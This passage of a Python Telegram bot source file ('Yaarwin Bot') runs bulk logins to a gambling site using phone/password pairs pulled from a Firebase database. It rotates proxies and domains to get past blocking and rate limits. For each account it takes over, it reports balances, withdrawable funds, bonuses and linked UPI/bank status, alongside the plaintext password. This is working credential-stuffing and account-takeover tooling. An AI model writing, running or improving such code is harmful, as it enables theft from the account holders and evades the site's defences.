    if s.get("first_deposit"):
        for dep in s["first_deposit"]:
            msg += "│ 🎉 " + dep + "\n"

    msg += "└─────────────────────┘\n\n"
    return msg


async def send_success_list(update, success_list, title, filter_fn=None, date_filter=None):
    if filter_fn:
        filtered = [s for s in success_list if filter_fn(s)]
    else:
        filtered = success_list

    if not filtered:
        await update.message.reply_text("📭 No records found!")
        return

    sorted_list = sort_by_balance(filtered)

    msg = title + "\n"
    msg += "═══════════════════════\n"
    msg += "Total: " + str(len(sorted_list)) + " IDs\n\n"

    for idx, s in enumerate(sorted_list):
        msg += format_success_entry(s, idx)

        if (idx + 1) % 3 == 0:
            try:
                await update.message.reply_text(msg, reply_markup=get_main_keyboard())
            except:
                pass
            msg = ""

    if msg.strip():
        try:
            await update.message.reply_text(msg, reply_markup=get_main_keyboard())
        except:
            pass

    await update.message.reply_text("═══════════════════════\n✅ Total: " + str(len(sorted_list)))


async def success_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    # Check for date filter
    if context.args and context.args[0].lower() == "today":
        success_list = get_user_success_by_date(user_id, "today")
        title = "📊 TODAY SUCCESS (Sorted by Balance)"
    else:
        success_list = get_user_success(user_id)
        title = "📊 ALL SUCCESS (Sorted by Balance)"

    if not success_list:
        await update.message.reply_text("📭 No history! Run /login first.")
        return

    await send_success_list(update, success_list, title)


async def balance_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if context.args and context.args[0].lower() == "today":
        success_list = get_user_success_by_date(user_id, "today")
        title = "💰 TODAY WITH BALANCE (High to Low)"
    else:
        success_list = get_user_success(user_id)
        title = "💰 WITH BALANCE (High to Low)"

    def has_balance(s):
        bal = parse_balance(s.get("balance", "₹0"))
        return bal > 0

    await send_success_list(update, success_list, title, has_balance)


async def firstdeposit_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if context.args and context.args[0].lower() == "today":
        success_list = get_user_success_by_date(user_id, "today")
        title = "🎉 TODAY WITH FIRST DEPOSIT BONUS"
    else:
        success_list = get_user_success(user_id)
        title = "🎉 WITH FIRST DEPOSIT BONUS"

    def has_first_deposit(s):
        return bool(s.get("first_deposit"))

    await send_success_list(update, success_list, title, has_first_deposit)


async def vip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if context.args and context.args[0].lower() == "today":
        success_list = get_user_success_by_date(user_id, "today")
        title = "👑 TODAY VIP WITH GREEN/RECEIVE REWARDS"
    else:
        success_list = get_user_success(user_id)
        title = "👑 VIP WITH GREEN/RECEIVE REWARDS"

    def has_vip_rewards(s):
        if s.get("vip_level_up_rewards"):
            for reward in s["vip_level_up_rewards"]:
                if reward.get("status") == "Receive":
                    return True
        return False

    await send_success_list(update, success_list, title, has_vip_rewards)


async def nobalance_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    if context.args and context.args[0].lower() == "today":
        success_list = get_user_success_by_date(user_id, "today")
        title = "❌ TODAY ZERO BALANCE"
    else:
        success_list = get_user_success(user_id)
        title = "❌ ZERO BALANCE"

    def no_balance(s):
        bal = parse_balance(s.get("balance", "₹0"))
        return bal == 0

    await send_success_list(update, success_list, title, no_balance)


async def clearsuccess_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    clear_user_success(user_id)
    await update.message.reply_text("🗑️ Cleared!")


# ============================
# LOGIN - FAST SERIAL with AUTO DOMAIN SWITCH
# ============================

async def login_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global STOP_NOW, DOMAIN_INDEX, DOMAIN_FAIL_COUNT
    STOP_NOW = False

    user_id = update.effective_user.id
    user_data = get_user_data(user_id)
    firebase_url = user_data.get("firebase_url")
    skip_count = user_data.get("skip_count", 0)

    if not firebase_url:
        await update.message.reply_text("❌ Set Firebase URL first!\n/setfirebase <url>")
        return

    all_db = load_clean_db()
    users = all_db.get(str(user_id))

    if not users:
        await update.message.reply_text("🔄 Fetching & cleaning Firebase data...")
        data = fetch_firebase(firebase_url)
        if not data:
            await update.message.reply_text("❌ Failed to fetch data! Check URL.")
            return
        users, _ = extract_users_from_firebase_with_stats(data)
        all_db[str(user_id)] = users
        save_clean_db(all_db)

    if not users:
        await update.message.reply_text("⚠️ No credentials found!")
        return

    total = len(users)
    if skip_count >= total:
        await update.message.reply_text("⚠️ Skip >= Total!")
        return

    to_process = users[skip_count:]
    process_count = len(to_process)

    working = find_working_domain()

    await update.message.reply_text(
        "🌐 Working Domain: " + working + "\n"
        "🔄 Auto-switch: ON (Domain slow = switch)\n\n"
        "📋 Total IDs: " + str(total) + "\n"
        "⏭️ Skip: " + str(skip_count) + "\n"
        "🎯 Process: " + str(process_count) + "\n\n"
        "⚡ NO TIMEOUT MODE (Website jitna time le, le)\n"
        "🔄 Retry until success (Fresh Chrome every time)\n"
        "⏭️ Wrong pass/Locked = Skip after 1 try\n"
        "🧹 Chrome cleanup every 10 IDs\n"
        "🎁 VIP: Current + Next level + Real bet\n"
        "🛑 /stop to STOP"
    )

    success_list = []
    failed_list = []
    skipped_list = []
    retry_count = 0
    processed_count = 0
    domain_switches = 0

    for idx, user in enumerate(to_process):
        if STOP_NOW:
            await update.message.reply_text("🛑 STOPPED by user!")
            break

        if idx > 0 and idx % 10 == 0:
            try:
                await update.message.reply_text(
                    "🧹 Chrome cleanup after " + str(idx) + " IDs...\n"
                    "   Memory cleanup in progress..."
                )
            except:
                pass
            gc.collect()
            time.sleep(2)
            try:
                await update.message.reply_text("✅ Cleanup done! Continuing...")
            except:
                pass

        actual = skip_count + idx + 1
        batch_num = idx + 1
        phone = user["phone"]
        password = user["password"]

        try:
            current_dom = get_current_domain()
            await update.message.reply_text(
                "🔄 [" + str(batch_num) + "/" + str(process_count) + "] | Total: [" + str(actual) + "/" + str(total) + "]\n"
                "🌐 Domain: " + current_dom + "\n"
                "📱 Phone: " + phone + "\n"
                "⏳ Starting login..."
            )
        except:
            pass

        start_time = time.time()
        attempt = 1
        max_attempts = 3
        result = None
        is_retry = False
        switched_in_session = False
        tried_proxies = []

        while attempt <= max_attempts:
            if STOP_NOW:
                break

            bot = GameBot(phone, password)
            try:
                if not bot.setup(exclude_proxies=tried_proxies):
                    result = {"type": "failed", "phone": phone, "reason": bot.reason, "is_proxy_error": True}
                else:
                    if bot.proxy:
                        tried_proxies.append(bot.proxy)
                    if bot.fast_login():
                        bot.get_all_details_real()
                        result = {
                            "type": "success",
                            "phone": phone,
                            "password": password,
                            "balance": bot.wallet,
                            "withdrawable": bot.withdrawable,
                            "vip_level": bot.vip_level,
                            "vip_next_level": bot.vip_next_level,
                            "vip_status": bot.vip_status,
                            "vip_bet_progress": bot.vip_bet_progress,
                            "vip_level_up_rewards": bot.vip_level_up_rewards,
                            "total_exp": bot.total_exp,
                            "payout_days": bot.payout_days,
                            "first_deposit": bot.first_deposit,
                            "upi": bot.upi_status,
                            "bank": bot.bank_status,
                            "arwallet": bot.arwallet,
                            "safe": bot.safe_balance,
                            "domain": bot.current_domain
                        }
                        if bot.domain_switched:
                            switched_in_session = True
                            domain_switches += 1
                    else:
                        result = {
                            "type": "failed",
                            "phone": phone,
                            "reason": bot.reason,
                            "is_proxy_error": bot.is_proxy_error,
                        }
                        if bot.domain_switched:
                            switched_in_session = True
                            domain_switches += 1
                bot.close()
            except Exception as e:
                try:
                    bot.close()
                except:
                    pass
                result = {"type": "failed", "phone": phone, "reason": "Crash: " + str(e)[:60], "is_proxy_error": False}

            if result["type"] == "failed":
                reason = result.get("reason", "")

                if "SKIP" in reason or "locked" in reason.lower() or "wrong" in reason.lower() or "disabled" in reason.lower():
                    result["skip"] = True
                    break

                is_net_or_proxy = result.get("is_proxy_error") or (
                    "Page not loaded" in reason or "Page load" in reason or "timeout" in reason.lower() or
                    "net::" in reason or "err_" in reason.lower() or "connection" in reason.lower() or
                    "network" in reason.lower() or "dns" in reason.lower() or "session not created" in reason.lower() or
                    "proxy" in reason.lower() or "429" in reason or "403" in reason or
                    "All domains failed" in reason
                )

                if is_net_or_proxy and attempt < max_attempts:
                    attempt += 1
                    is_retry = True
                    retry_count += 1

                    # First retry: switch proxy only. Later retry: also switch domain.
                    if attempt >= max_attempts:
                        new_domain = switch_domain()
                        domain_switches += 1
                        switched_in_session = True
                        switch_note = "🌐 Switched Proxy + Domain: " + new_domain
                    else:
                        switch_note = "🛡 Switched to fresh healthy proxy"

                    try:
                        await update.message.reply_text(
                            "🔄 [" + str(batch_num) + "/" + str(process_count) + "] | Total: [" + str(actual) + "/" + str(total) + "]\n"
                            "📱 " + phone + "\n"
                            "⚠️ " + reason + "\n"
                            + switch_note + "\n"
                            "🔁 Retrying (Attempt " + str(attempt) + "/" + str(max_attempts) + ")..."
                        )
                    except:
                        pass
                    time.sleep(1.5)
                    continue

                break
            else:
                break

        elapsed = time.time() - start_time
        processed_count += 1

        if result["type"] == "success":
            add_success(user_id, result)
            success_list.append(result)

            vip_summary = ""
            if result.get("vip_level_up_rewards"):
                for reward in result["vip_level_up_rewards"]:
                    r_type = reward.get("type", "Level Up")
                    amt = reward.get("amount", "0")
                    status = reward.get("status", "Unknown")
                    if status == "Receive":
                        vip_summary += "\n   🟢 " + r_type + ": ₹" + amt + " | Receive (GREEN)"
                    elif status == "Received":
                        vip_summary += "\n   ⬜ " + r_type + ": ₹" + amt + " | Received (Done)"
                    else:
                        vip_summary += "\n   ❓ " + r_type + ": ₹" + amt + " | " + status
            else:
                vip_summary = "\n   ❌ No VIP rewards"

            retry_msg = "\n   🔁 Retried: Yes" if is_retry else ""
            domain_msg = "\n   🌐 Domain: " + result.get("domain", get_current_domain()) if result.get("domain") else ""
            switch_msg = "\n   🔄 Domain Switched: Yes" if switched_in_session else ""

            msg = (
                "✅ [" + str(batch_num) + "/" + str(process_count) + "] | Total: [" + str(actual) + "/" + str(total) + "]\n"
                "═══════════════════════════════════\n"
                "✅     L O G I N   S U C C E S S     ✅\n"
                "⏱️ " + str(round(elapsed, 1)) + " sec" + retry_msg + domain_msg + switch_msg + "\n"
                "═══════════════════════════════════\n\n"
                "📱 Phone: " + result["phone"] + "\n"
                "🔑 Pass:  " + result["password"] + "\n\n"
            )

            msg += (
                "💰 BALANCE:\n"
                "   Total: " + result["balance"] + "\n"
            )
            if result.get("withdrawable") and result["withdrawable"] != "N/A":
                msg += "   Withdrawable: " + result["withdrawable"] + "\n"
            if result.get("safe") and result["safe"] != "N/A":
                msg += "   Safe: " + result["safe"] + "\n"
            if result.get("arwallet") and result["arwallet"] != "N/A":
                msg += "   ARWallet: " + result["arwallet"] + "\n"
            msg += "\n"

            if result.get("vip_status"):
                msg += "👑 VIP STATUS:\n   " + result["vip_status"] + "\n"
            else:
                msg += (
                    "👑 VIP:\n"
                    "   Level: VIP " + result["vip_level"] + "\n"
                )
                if result.get("vip_bet_progress"):
                    msg += "   Bet: " + result["vip_bet_progress"] + "\n"

            if result.get("total_exp") and result["total_exp"] != "0":
                msg += "\n   📊 Total EXP: " + result["total_exp"] + "\n"
            if result.get("payout_days") and result["payout_days"] != "0":
                msg += "   📅 Payout: " + result["payout_days"] + " Days\n"

            msg += "\n   🎁 VIP REWARDS:" + vip_summary + "\n\n"

            if result["first_deposit"]:
                msg += "🎉 FIRST DEPOSIT (CLAIM AVAILABLE):\n"
                for dep in result["first_deposit"]:
                    msg += "   " + dep + "\n"
                msg += "\n"
            else:
                msg += "🎉 FIRST DEPOSIT: None available\n\n"

            msg += (
                "💳 PAYMENT:\n"
                "   UPI:  " + result["upi"] + "\n"
                "   Bank: " + result["bank"] + "\n\n"
                "═══════════════════════════════════"
            )

            try:
                await update.message.reply_text(msg, reply_markup=get_main_keyboard())
            except Exception as e:
                logger.error("Send success error: " + str(e))
                pass

        elif result["type"] == "failed":
            failed_list.append(result)
            reason = result.get("reason", "Failed")

            if result.get("skip") or "SKIP" in reason or "locked" in reason.lower() or "wrong" in reason.lower():
                skipped_list.append(result)
                try:
                    await update.message.reply_text(
                        "⏭️ [" + str(batch_num) + "/" + str(process_count) + "] | Total: [" + str(actual) + "/" + str(total) + "]\n"
                        "📱 " + phone + "\n"
                        "❌ " + reason + "\n"
                        "⏱️ " + str(round(elapsed, 1)) + " sec → SKIPPED (Wrong Pass/Locked)"
                    )
                except:
                    pass
            else:
                try:
                    retry_info = "\n   🔁 Retried: Yes (until success)" if is_retry else ""
                    switch_info = "\n   🔄 Domain Switched: Yes" if switched_in_session else ""
                    await update.message.reply_text(
                        "❌ [" + str(batch_num) + "/" + str(process_count) + "] | Total: [" + str(actual) + "/" + str(total) + "]\n"
                        "📱 " + phone + "\n"
                        "❌ " + reason + "\n"
                        "⏱️ " + str(round(elapsed, 1)) + " sec" + retry_info + switch_info + "\n"
                        "   (Will retry in next /login run)"
                    )
                except:
                    pass

        if processed_count % 5 == 0 or idx == len(to_process) - 1:
            try:
                summary_msg = (
                    "📊 RUNNING SUMMARY\n"
                    "═══════════════════════\n"
                    "🌐 Current Domain: " + get_current_domain() + "\n"
                    "✅ Processed: " + str(processed_count) + "/" + str(process_count) + "\n"
                    "🎯 Success: " + str(len(success_list)) + "\n"
                    "❌ Failed (Will retry next run): " + str(len(failed_list)) + "\n"
                    "⏭️ Skipped (Wrong Pass/Locked): " + str(len(skipped_list)) + "\n"
                    "🔄 Total Retries: " + str(retry_count) + "\n"
                    "🌐 Domain Switches: " + str(domain_switches) + "\n"
                    "═══════════════════════"
                )
                await update.message.reply_text(summary_msg)
            except:
                pass

        gc.collect()

    report = (
        "╔═══════════════════════════════════╗\n"
        "║      F I N A L   R E P O R T      ║\n"
        "╚═══════════════════════════════════╝\n\n"
        "🌐 Final Domain: " + get_current_domain() + "\n"
        "📊 Total IDs: " + str(total) + "\n"
        "⏭️ Skip Setting: " + str(skip_count) + "\n"
        "🎯 Processed: " + str(processed_count) + "\n"
        "✅ Success: " + str(len(success_list)) + "\n"
        "❌ Failed (Will retry next run): " + str(len(failed_list)) + "\n"
        "⏭️ Skipped (Wrong Pass/Locked): " + str(len(skipped_list)) + "\n"
        "🔄 Total Retries: " + str(retry_count) + "\n"
        "🌐 Domain Switches: " + str(domain_switches) + "\n\n"
    )

    if success_list:
        sorted_success = sort_by_balance(success_list)
        report += "💰 TOP BALANCES:\n"
        for i, s in enumerate(sorted_success[:10]):
            report += str(i+1) + ". " + s["phone"] + " → " + s["balance"] + "\n"

        vip_reward_count = 0
        for s in success_list:
            if s.get("vip_level_up_rewards"):
                for reward in s["vip_level_up_rewards"]:
                    if reward.get("status") == "Receive":
                        vip_reward_count += 1

        if vip_reward_count > 0:
            report += "\n🎁 Total VIP Receive Rewards: " + str(vip_reward_count) + "\n"

    if failed_list:
        report += "\n❌ Failed: " + str(len(failed_list))

    report += "\n\n📊 /balance /firstdeposit /vip /nobalance"

    await update.message.reply_text(report)


# ============================
# BOTTOM BUTTONS & SPEED MENU
# ============================

SPEED_PRESETS = {
    "speed_vfast":  ("Very Fast", 0.3, "2–3 accounts/sec"),
    "speed_fast":   ("Fast",      0.7, "1–1.5 accounts/sec"),
    "speed_medium": ("Medium",    1.0, "1 account/sec"),
    "speed_normal": ("Normal",    2.0, "1 account / 2 sec (Recommended)"),
    "speed_safe":   ("Safe",      3.5, "1 account / 3.5 sec (Extra Safe)"),
}

def get_main_keyboard():
    return ReplyKeyboardMarkup(
        [
            ["🚀 Start Login", "🛑 Stop"],
            ["📊 Status", "⚡ Speed"],
            ["✅ Success", "💰 Balance"],
            ["👑 VIP", "🧹 Clear All"],
        ],
        resize_keyboard=True,
        is_persistent=True,
    )

def get_speed_inline_menu():
    buttons = [
        [InlineKeyboardButton("⚡ Very Fast (0.3s) — 2–3/sec", callback_data="speed_vfast")],
        [InlineKeyboardButton("🔥 Fast (0.7s) — 1–1.5/sec", callback_data="speed_fast")],
        [InlineKeyboardButton("⚖️ Medium (1.0s) — 1/sec", callback_data="speed_medium")],
        [InlineKeyboardButton("🐢 Normal (2.0s) — Recommended", callback_data="speed_normal")],
        [InlineKeyboardButton("🛡 Safe (3.5s) — Extra Safe", callback_data="speed_safe")],
    ]
    return InlineKeyboardMarkup(buttons)

async def menu_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        f"🎮 Menu ready!\n⚡ Current Speed Delay: `{REQUEST_DELAY}s`\nNeeche buttons use karo:",
        reply_markup=get_main_keyboard(),
        parse_mode="Markdown",
    )

async def speed_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        f"⚡ **Speed Select Karo**\nAbhi set hai: `{REQUEST_DELAY}s` delay",
        reply_markup=get_speed_inline_menu(),
        parse_mode="Markdown",
    )

async def speed_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global REQUEST_DELAY
    query = update.callback_query
    await query.answer()
    key = query.data
    if key in SPEED_PRESETS:
        label, delay, desc = SPEED_PRESETS[key]
        REQUEST_DELAY = delay
        await query.edit_message_text(
            f"✅ Speed Updated!\n\n"
            f"⚡ Mode: **{label}**\n"
            f"⏱ Delay: `{delay}s`\n"
            f"ℹ️ {desc}",
            parse_mode="Markdown",
        )

async def clear_all_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global STOP_NOW, REQUEST_DELAY
    STOP_NOW = True
    REQUEST_DELAY = 2.0
    try:
        save_user_data({})
        save_success_history({})
        save_clean_db({})
    except Exception:
        pass
    await update.message.reply_text(
        "🧹 **All Data Cleared!**\n\n"
        "• Firebase URL reset\n"
        "• Skip count reset\n"
        "• Success history deleted\n"
        "• Speed reset to Normal (`2.0s`)\n\n"
        "Bot ab bilkul fresh hai! Naya URL dalo: `/setfirebase <url>`",
        reply_markup=get_main_keyboard(),
        parse_mode="Markdown",
    )

async def button_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = (update.message.text or "").strip()
    if text == "🚀 Start Login":
        await login_cmd(update, context)
    elif text == "🛑 Stop":
        await stop_cmd(update, context)
    elif text == "📊 Status":
        await status_cmd(update, context)
    elif text == "⚡ Speed":
        await speed_cmd(update, context)
    elif text == "✅ Success":
        await success_cmd(update, context)
    elif text == "💰 Balance":
        await balance_cmd(update, context)
    elif text == "👑 VIP":
        await vip_cmd(update, context)
    elif text == "🧹 Clear All":
        await clear_all_cmd(update, context)


# ============================
# PROXY MANAGEMENT COMMANDS
# ============================

async def proxies_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    lines = proxy_manager.get_summary_lines()
    if not lines:
        await update.message.reply_text("📭 Koi proxy configured nahi hai! `/addproxy <url>` se add karo.", parse_mode="Markdown")
        return
    msg = f"🛡 **Proxy Status ({len(lines)} total)**\n\n" + "\n\n".join(lines)
    msg += "\n\nCommands: `/testproxies` | `/addproxy <url>` | `/removeproxy <num>` | `/resetproxies`"
    await update.message.reply_text(msg, parse_mode="Markdown")

async def testproxies_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not proxy_manager.proxies:
        await update.message.reply_text("📭 Koi proxy list mein nahi hai!")
        return
    await update.message.reply_text(f"⏳ Testing {len(proxy_manager.proxies)} proxies (live IP & latency check)...")
    working = 0
    results = []
    for idx, p in enumerate(list(proxy_manager.proxies), 1):
        ok, ip, lat, err = await asyncio.to_thread(proxy_manager.test_single, p)
        if ok:
            working += 1
            results.append(f"{idx}. `{mask_proxy(p)}` → ✅ `{ip}` ({lat}s)")
        else:
            results.append(f"{idx}. `{mask_proxy(p)}` → ❌ {err} ({lat}s)")
    msg = f"🧪 **Proxy Test Report: {working}/{len(proxy_manager.proxies)} Working**\n\n" + "\n".join(results)
    await update.message.reply_text(msg, parse_mode="Markdown")

async def addproxy_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("Usage: `/addproxy http://user:pass@ip:port`", parse_mode="Markdown")
        return
    ok, msg = proxy_manager.add_proxy(context.args[0])
    await update.message.reply_text(("✅ " if ok else "❌ ") + msg)

async def removeproxy_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("Usage: `/removeproxy <number>` (see `/proxies`)", parse_mode="Markdown")
        return
    try:
        num = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ Valid number daalo!")
        return
    ok, msg = proxy_manager.remove_proxy(num)
    await update.message.reply_text(("✅ " if ok else "❌ ") + msg)

async def resetproxies_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    proxy_manager.reset_cooldowns()
    await update.message.reply_text("✅ Sabhi proxies ke cooldown aur fail counts reset ho gaye!")


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if update and update.effective_message:
            await update.message.reply_text("❌ Error: " + str(context.error)[:100])
    except:
        pass


def main():
    print("🚀 Starting Yaarwin Bot - ULTIMATE v26...")
    print("   ✅ Chrome Refresh Mode (No data delete)")
    print("   ✅ Instant Skip: Wrong pass/Locked")
    print("   ✅ Payment Removed (Fast)")
    print("   ✅ Date Filter: /success today, /balance today, etc.")
    print("   ✅ Auto Domain Switch")
    print("   ✅ Official domains: yaarwin.click, .club, .net, .org, .sbs, .xyz")

    working = find_working_domain()
    print("   ✅ Working domain: " + working)

    app = Application.builder().token(BOT_TOKEN).concurrent_updates(True).build()

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("setfirebase", setfirebase_cmd))
    app.add_handler(CommandHandler("setskip", setskip_cmd))
    app.add_handler(CommandHandler("login", login_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("status", status_cmd))
    app.add_handler(CommandHandler("success", success_cmd))
    app.add_handler(CommandHandler("balance", balance_cmd))
    app.add_handler(CommandHandler("firstdeposit", firstdeposit_cmd))
    app.add_handler(CommandHandler("vip", vip_cmd))
    app.add_handler(CommandHandler("nobalance", nobalance_cmd))
    app.add_handler(CommandHandler("clearsuccess", clearsuccess_cmd))
    app.add_handler(CommandHandler("menu", menu_cmd))
    app.add_handler(CommandHandler("speed", speed_cmd))
    app.add_handler(CommandHandler("clearall", clear_all_cmd))
    app.add_handler(CommandHandler("proxies", proxies_cmd))
    app.add_handler(CommandHandler("testproxies", testproxies_cmd))
    app.add_handler(CommandHandler("addproxy", addproxy_cmd))
    app.add_handler(CommandHandler("removeproxy", removeproxy_cmd))
    app.add_handler(CommandHandler("resetproxies", resetproxies_cmd))
    app.add_handler(CallbackQueryHandler(speed_callback, pattern="^speed_"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, button_text_handler))
    app.add_error_handler(error_handler)

    print("✅ Ready! Use /start for commands.")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
